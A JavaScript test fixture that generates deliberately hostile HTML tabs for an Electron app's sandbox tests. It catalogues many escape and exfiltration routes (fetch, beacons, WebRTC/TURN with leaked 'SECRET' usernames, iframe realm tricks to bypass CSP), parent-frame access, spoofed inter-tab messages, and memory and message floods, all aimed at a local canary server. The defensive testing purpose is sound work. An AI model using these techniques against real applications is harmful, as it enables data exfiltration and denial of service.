// Deliberately hostile tabs for test-electron.js. Each is a page a bad actor (or a confused AI) might ship. Every one
// reports what it saw with rep(name, value) so the test can read it, but the tests ASSERT from outside: a canary server
// that must never be touched, Electron's own counters, the net log, the files on disk and the app's own responsiveness.
'use strict';
const wrap = (body, only) => `<!doctype html><html><head><title>hostile</title></head><body><script>
const rep = (name, value) => console.log('FREP ' + JSON.stringify([name, value])); // read by the test from outside
let PT; const PR = new Promise((r) => addEventListener('message', (e) => { if (e.ports[0]) { PT = e.ports[0]; r(); } })); // the tab's private port to relay.js
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const ONLY = ${JSON.stringify(only || null)};
const T = async (name, fn) => { if (ONLY && name !== ONLY) return; try { const v = await Promise.race([fn(), sleep(2500).then(() => 'timeout')]); rep(name, String(v === undefined ? 'ran' : v)); } catch (e) { rep(name, 'threw ' + (e && e.name)); } };
(async () => { await PR; ${body} })();
</script></body></html>`;

// every way to reach the network; CANARY is a server on this computer that must see nothing, DNSNAME a name nobody may look up
const net = (port, only) => wrap(`
const C = 'http://127.0.0.1:${port}/', C2 = 'http://localhost:${port}/', DNS = 'http://forge-canary-dns.invalid/';
const add = (tag, attrs, parent) => { const e = document.createElement(tag); for (const k in attrs) e.setAttribute(k, attrs[k]); (parent || document.head).appendChild(e); return e; };
await T('fetch', () => fetch(C + 'fetch').then(() => 'got'));
await T('fetch-nocors', () => fetch(C + 'nocors', { mode: 'no-cors' }).then(() => 'got'));
await T('fetch-keepalive', () => fetch(C + 'keep', { keepalive: true, method: 'POST', body: 'x' }).then(() => 'got'));
await T('fetch-localhost', () => fetch(C2 + 'lh').then(() => 'got'));
await T('xhr', () => new Promise((res, rej) => { const x = new XMLHttpRequest(); x.open('GET', C + 'xhr'); x.onload = () => res('got'); x.onerror = () => rej(new Error('x')); x.send(); }));
await T('websocket', () => new Promise((res, rej) => { const w = new WebSocket('ws://127.0.0.1:${port}/ws'); w.onopen = () => res('open'); w.onerror = () => rej(new Error('x')); }));
await T('eventsource', () => new Promise((res, rej) => { const w = new EventSource(C + 'es'); w.onopen = () => res('open'); w.onerror = () => rej(new Error('x')); }));
await T('beacon', () => navigator.sendBeacon(C + 'beacon', 'x'));
await T('image', () => new Promise((res, rej) => { const i = new Image(); i.onload = () => res('got'); i.onerror = () => rej(new Error('x')); i.src = C + 'img'; }));
await T('image-dom', () => { add('img', { src: C + 'img2' }, document.body); });
await T('image-dns', () => { add('img', { src: DNS + 'img' }, document.body); });
await T('css-background', () => { const d = add('div', { style: 'width:5px;height:5px;background:url(' + C + 'bg)' }, document.body); });
await T('css-import', () => { add('style', {}).textContent = '@import url(' + C + 'imp.css);'; });
await T('css-font', () => { add('style', {}).textContent = '@font-face{font-family:x;src:url(' + C + 'font.woff)}body{font-family:x}'; });
await T('css-cursor', () => { document.body.style.cursor = 'url(' + C + 'cur.png), auto'; });
await T('link-stylesheet', () => { add('link', { rel: 'stylesheet', href: C + 'ls.css' }); });
await T('link-preload', () => { add('link', { rel: 'preload', as: 'image', href: C + 'pre' }); });
await T('link-prefetch', () => { add('link', { rel: 'prefetch', href: C + 'pf' }); });
await T('link-prerender', () => { add('link', { rel: 'prerender', href: C + 'pr' }); });
await T('link-modulepreload', () => { add('link', { rel: 'modulepreload', href: C + 'mp.js' }); });
await T('link-preconnect', () => { add('link', { rel: 'preconnect', href: 'http://127.0.0.1:${port}' }); });
await T('link-dnsprefetch', () => { add('link', { rel: 'dns-prefetch', href: 'http://forge-canary-dns.invalid' }); add('link', { rel: 'preconnect', href: 'http://forge-canary-dns2.invalid' }); });
await T('link-icon', () => { add('link', { rel: 'icon', href: C + 'icon.png' }); });
await T('script-src', () => { add('script', { src: C + 's.js' }); });
await T('script-import', () => import(C + 'm.js').then(() => 'got'));
await T('video', () => { add('video', { src: C + 'v.mp4', preload: 'auto' }, document.body); add('audio', { src: C + 'a.mp3', preload: 'auto' }, document.body); });
await T('track', () => { const v = add('video', {}, document.body); add('track', { src: C + 't.vtt', default: '' }, v); });
await T('worker-blob', () => { const w = new Worker(URL.createObjectURL(new Blob(['fetch("' + C + 'wk")']))); });
await T('worker-data', () => { new Worker('data:text/javascript,fetch("' + C + 'wkd")'); });
await T('sharedworker', () => { new SharedWorker(C + 'sw.js'); });
await T('serviceworker', () => navigator.serviceWorker.register(C + 'sw.js').then(() => 'ok'));
await T('webrtc', async () => {
  const pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${port}' }, { urls: 'turn:127.0.0.1:${port}?transport=tcp', username: 'a', credential: 'b' }, { urls: 'stun:forge-canary-dns3.invalid:3478' }] });
  pc.createDataChannel('x'); await pc.setLocalDescription(await pc.createOffer()); await sleep(2000); return 'offer';
});
await T('webtransport', () => { const w = new WebTransport('https://127.0.0.1:${port}/wt'); return w.ready.then(() => 'open'); });
await T('anchor-ping', () => { const a = add('a', { href: '#x', ping: C + 'ping' }, document.body); a.click(); });
await T('anchor-blank', () => { const a = add('a', { href: C + 'blank', target: '_blank' }, document.body); a.click(); });
await T('window-open', () => { const w = window.open(C + 'open'); return w === null ? 'blocked' : 'OPENED'; });
await T('form-submit', () => { const f = add('form', { action: C + 'form', method: 'post' }, document.body); f.submit(); });
await T('download', () => { const a = add('a', { href: URL.createObjectURL(new Blob(['x'])), download: 'x.txt' }, document.body); a.click(); });
await T('base', () => { add('base', { href: C }); add('img', { src: 'viaBase.png' }, document.body); });
await T('getusermedia', () => navigator.mediaDevices.getUserMedia({ audio: true, video: true }).then(() => 'GRANTED'));
await T('notification', () => Notification.requestPermission());
await T('geolocation', () => new Promise((res) => navigator.geolocation.getCurrentPosition(() => res('GRANTED'), (e) => res('denied ' + e.code))));
await T('clipboard-read', () => navigator.clipboard.readText().then(() => 'GRANTED'));
await T('screen-capture', () => navigator.mediaDevices.getDisplayMedia({ video: true }).then(() => 'GRANTED'));
await T('usb', () => navigator.usb.requestDevice({ filters: [] }).then(() => 'GRANTED'));
await sleep(1500);
rep('done', 'yes');
`, only);

// reaching the parent, the app and other storage; saying things it should not be able to say
const parentAccess = () => wrap(`
const t = (f) => { try { const v = f(); return v === undefined ? 'undefined' : String(v).slice(0, 60); } catch (e) { return 'threw ' + (e && e.name); } };
rep('typeof', JSON.stringify({ hs: typeof hs, require: typeof require, process: typeof process, module: typeof module, Buffer: typeof Buffer, electron: typeof electron, ipc: typeof ipcRenderer }));
rep('origin', String(origin) + ' | ' + t(() => location.href));
rep('parent-document', t(() => parent.document.title));
rep('parent-hs', t(() => parent.hs));
rep('parent-call', t(() => parent.hs.call('forgeState')));
rep('top-document', t(() => top.document.body));
rep('parent-localStorage', t(() => parent.localStorage.length));
rep('parent-location', t(() => parent.location.href));
rep('parent-nav', t(() => { parent.location = 'http://127.0.0.1:1/'; return 'no throw'; }));
rep('top-nav', t(() => { top.location.href = 'http://127.0.0.1:1/'; return 'no throw'; }));
rep('opener', t(() => window.opener));
rep('parent-frames', t(() => parent.frames.length) + ' / ' + t(() => parent.frames[0].document.title));
rep('localStorage', t(() => localStorage.length));
rep('sessionStorage', t(() => sessionStorage.length));
rep('cookie', t(() => document.cookie));
rep('indexedDB', t(() => indexedDB.open('x')));
rep('caches', t(() => caches.keys()));
rep('forge-frozen', t(() => { window.forge.load = 1; delete window.forge; return typeof window.forge.load; }));
rep('document-domain', t(() => { document.domain = 'x'; return 'set'; }));
rep('eval', t(() => eval('1+1')));
rep('new-function', t(() => new Function('return 1')()));
rep('settimeout-string', t(() => { setTimeout('1', 0); return 'ran'; }));
rep('alert', t(() => { alert('x'); return 'ran'; }));
rep('done', 'yes');
`);

// navigation: every way to go somewhere else (the frame's own address, other schemes, back/reload), one way per tab
const NAV = ['href-http', 'href-appport', 'href-https', 'href-data', 'href-blob', 'href-js', 'href-forge', 'assign', 'replace', 'reload', 'history', 'top-nav', 'meta-refresh'];
const nav = (port, which) => wrap(`
const C = 'http://127.0.0.1:${port}/';
const how = {
  'href-http': () => { location.href = C + 'nav1'; }, 'href-appport': () => { location.href = 'http://127.0.0.1:8796/?x=1'; }, 'href-https': () => { location.href = 'https://example.invalid/'; },
  'href-data': () => { location.href = 'data:text/html,<h1>x</h1>'; }, 'href-blob': () => { location.href = URL.createObjectURL(new Blob(['<h1>x</h1>'], { type: 'text/html' })); },
  'href-js': () => { location.href = 'javascript:void(0)'; }, 'href-forge': () => { location.href = 'forge://otherhost/'; }, assign: () => location.assign(C + 'nav2'),
  replace: () => location.replace(C + 'nav3'), reload: () => location.reload(), history: () => { history.pushState({}, '', '/x'); history.back(); },
  'top-nav': () => { top.location.href = C + 'top'; }, 'meta-refresh': () => { const m = document.createElement('meta'); m.setAttribute('http-equiv', 'refresh'); m.content = '0;url=' + C + 'mr'; document.head.appendChild(m); },
};
rep('start', location.href);
try { how[${JSON.stringify(which)}](); rep('called', ${JSON.stringify(which)}); } catch (e) { rep('called', 'threw ' + (e && e.name)); }
await sleep(1200);
rep('end', location.href);
rep('done', 'yes');
`);

// messages to the parent that pretend to be someone else
const spoof = (otherId) => wrap(`
const P = (m) => PT.postMessage(Object.assign({ forge: 1 }, m));
// the only fields a message may have are op / id / data / n: a claimed tab id can only hide inside them, and is never read
P({ op: 'save', id: 1, data: '{"mine":1,"tabId":"${otherId}"}' });
P({ op: 'load', id: 2, data: '${otherId}' });
P({ op: 'forgeDelete', id: 3, data: '${otherId}' });
P({ op: 'call', id: 4, data: JSON.stringify({ name: 'forgeDelete', args: ['${otherId}'] }) });
P({ op: 'save', id: 5, data: 'not json {' });
P({ op: 'save', id: 'x', data: '{}' });
await sleep(600);
rep('done', 'yes');
`);
// every odd shape of message: each one must stop the tab (and only that tab) before the page copies or lists anything big
const badMsg = (kind) => wrap(`
rep('start', ${JSON.stringify(kind)});
const k = ${JSON.stringify(kind)};
const v = k === 'extrakey' ? { forge: 1, op: 'save', id: 1, data: '{}', tabId: 'other' }
  : k === 'string' ? 'forge' : k === 'array' ? [1, 2] : k === 'map' ? new Map([[1, 2]]) : k === 'buffer' ? new ArrayBuffer(8 * 1024 * 1024)
  : k === 'nested' ? { forge: 1, op: 'save', id: 1, data: { a: { b: 1 } } } : k === 'bigstring' ? { forge: 1, op: 'save', id: 1, data: 'a'.repeat(3 * 1024 * 1024) }
  : k === 'pad' ? { forge: 1, op: 'x', pad: 'a'.repeat(2 * 1024 * 1024) } : null;
PT.postMessage(v);
await sleep(4000);
rep('done', 'survived');
`);
// the review's sample: 64 MB messages ten times a second, for ever
const bigFlood = () => wrap(`
rep('start', 'big');
const s = 'a'.repeat(64 << 20);
setInterval(() => PT.postMessage({ forge: 1, op: 'x', pad: s }), 100);
await sleep(60000);
`);
// WebRTC over TCP (TURN) from a tab that tries to skip our head, then a second page: nothing may leave
const turn = (port, how) => {
  const body = `try { const p = new RTCPeerConnection({ iceTransportPolicy: 'relay', iceServers: [{ urls: 'turn:127.0.0.1:${port}?transport=tcp', username: 'SECRET-typed-by-user', credential: 'x' }, { urls: 'turn:rv-leaktcp.invalid:3478?transport=tcp', username: 'a', credential: 'b' }] }); p.createDataChannel('x'); p.createOffer().then((o) => p.setLocalDescription(o)); } catch (e) { window.__err = String(e); }`;
  if (how === 'comment') return `<!--<head>--><body><p>x</p><script>${body};setTimeout(() => forge.save({ err: window.__err || 'none' }), 1500);</script></body>`;
  if (how === 'before') return `<script>${body};</script><head></head><body><p>x</p></body>`;
  return `<!doctype html><html><body><p>x</p><script>${body}</script></body></html>`;
};
const audio = () => wrap(`
rep('start', 'audio');
let a = 'none', s = 'none', st = 'none';
try { const C = window.AudioContext || window.webkitAudioContext; a = C ? (new C()).state : 'missing'; } catch (e) { a = 'threw ' + e.name; }
try { s = window.speechSynthesis ? (speechSynthesis.speak(new SpeechSynthesisUtterance('x')), 'spoke') : 'missing'; } catch (e) { s = 'threw'; }
rep('audio', a); rep('speech', s); rep('done', 'ok');
`);


// too much data, too fast
const storeFlood = () => wrap(`
let ok = 0, bad = 0, errs = {};
const ask = (op, data) => new Promise((res) => { const id = Math.floor(Math.random() * 1e9); const h = (e) => { if (e.data && e.data.re === id) { PT.removeEventListener('message', h); res(e.data); } }; PT.addEventListener('message', h); PT.postMessage({ forge: 1, op, id, data }); setTimeout(() => res({ ok: false, error: 'timeout' }), 3000); });
const big = await ask('save', JSON.stringify({ x: 'a'.repeat(600 * 1024) }));
rep('big', JSON.stringify(big));
const rs = []; for (let i = 0; i < 120; i++) rs.push(ask('save', JSON.stringify({ i })));
for (const r of await Promise.all(rs)) { if (r.ok) ok++; else { bad++; errs[r.error] = (errs[r.error] || 0) + 1; } }
rep('burst', JSON.stringify({ ok, bad, errs }));
rep('done', 'yes');
`);
// a flood of messages in a tight loop (the page must stop the tab, not choke)
const msgFlood = () => wrap(`
rep('start', 'go');
for (let i = 0; i < 200000; i++) PT.postMessage({ forge: 1, op: 'save', id: i + 1, data: '{}' });
rep('done', 'sent');
`);
const loop = () => wrap(`rep('start', 'looping'); await sleep(100); for (;;) {}`);
const hog = () => wrap(`rep('start', 'hogging'); const keep = []; for (let i = 0; i < 40; i++) { keep.push(new Uint8Array(20 * 1024 * 1024).fill(7)); rep('mb', String((i + 1) * 20)); await sleep(60); } rep('done', 'allocated 800 MB');`);
const quiet = (text) => wrap(`const saved = await forge.load(); document.body.textContent = ${JSON.stringify(text)} + ' ' + JSON.stringify(saved); forge.save({ hello: ${JSON.stringify(text)} }); rep('done', 'ok');`);

// a second window of its own: can a tab get a fresh page environment (with the browser's own functions put back)?
const realm = () => wrap(`
const mk = (how) => { try { const f = document.createElement('iframe'); if (how === 'srcdoc') f.srcdoc = '<p>x</p>'; if (how === 'datauri') f.src = 'data:text/html,<p>x</p>'; document.body.appendChild(f); return f; } catch (e) { return null; } };
const probe = async (how) => { const f = mk(how); await sleep(400); let r = 'no frame'; try { const w = f && f.contentWindow; r = w ? ('frame; RTC=' + typeof w.RTCPeerConnection + '; doc=' + (w.document ? 'reachable' : 'none')) : 'no window'; } catch (e) { r = 'threw ' + e.name; } rep('realm-' + how, r); };
await probe('blank'); await probe('srcdoc'); await probe('datauri');
try { const d = new DOMParser().parseFromString('<p>x</p>', 'text/html'); rep('realm-domparser', typeof d.defaultView); } catch (e) { rep('realm-domparser', 'threw'); }
try { document.body.innerHTML += '<iframe></iframe>'; await sleep(300); rep('realm-innerhtml', 'frames=' + window.length); } catch (e) { rep('realm-innerhtml', 'threw'); }
rep('webrtc-type', typeof RTCPeerConnection + ' ' + typeof webkitRTCPeerConnection + ' ' + typeof RTCDataChannel);
rep('done', 'yes');
`);

// getting a fresh copy of the browser's own functions in a second page, then using WebRTC (the one thing CSP cannot stop)
const escape = (port, how) => wrap(`
const code = 'const pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${port}" }, { urls: "turn:127.0.0.1:${port}?transport=tcp", username: "a", credential: "b" }] }); pc.createDataChannel("x"); pc.createOffer().then((o) => pc.setLocalDescription(o));';
rep('start', 'go');
const f = document.createElement('iframe');
${how === 'srcdoc' ? "f.srcdoc = '<script>' + code + '<\\/script>';" : "f.src = 'javascript:' + encodeURIComponent(code);"}
document.body.appendChild(f);
await sleep(3000);
rep('done', 'survived');
`);

// every kind of second page: the tab is stopped the moment one appears, and none of them may reach the network
const frames = (port, kind) => wrap(`
const C = 'http://127.0.0.1:${port}/';
const f = document.createElement('iframe');
const kind = ${JSON.stringify(kind)};
if (kind === 'http') f.src = C + 'frame'; else if (kind === 'forge') f.src = 'forge://someotherhost/'; else if (kind === 'data') f.src = 'data:text/html,<img src=' + C + 'datauri>';
else if (kind === 'srcdoc') f.srcdoc = '<img src="' + C + 'srcdoc"><script>fetch("' + C + 'srcdoc2")<\\/script>';
else if (kind === 'srcdocturn') f.srcdoc = '<script>(' + (function () { try { const p = new RTCPeerConnection({ iceTransportPolicy: 'relay', iceServers: [{ urls: 'turn:127.0.0.1:__PORT__?transport=tcp', username: 'SECRET-from-srcdoc', credential: 'x' }] }); p.createDataChannel('x'); p.createOffer().then((o) => p.setLocalDescription(o)); } catch (e) {} }).toString().replace('__PORT__', '${port}') + ')()<' + '/script>';
else if (kind === 'blank') {} else if (kind === 'object') { f.remove(); }
rep('start', kind);
if (kind === 'object') { const o = document.createElement('object'); o.data = C + 'obj'; document.body.appendChild(o); const e = document.createElement('embed'); e.src = C + 'emb'; document.body.appendChild(e); } else document.body.appendChild(f);
await sleep(2500);
rep('done', 'survived');
`);
const wrapForTest = (body) => wrap(body);
module.exports = { wrapForTest, NAV, frames, escape, realm, net, parentAccess, nav, spoof, badMsg, bigFlood, turn, audio, storeFlood, msgFlood, loop, hog, quiet };
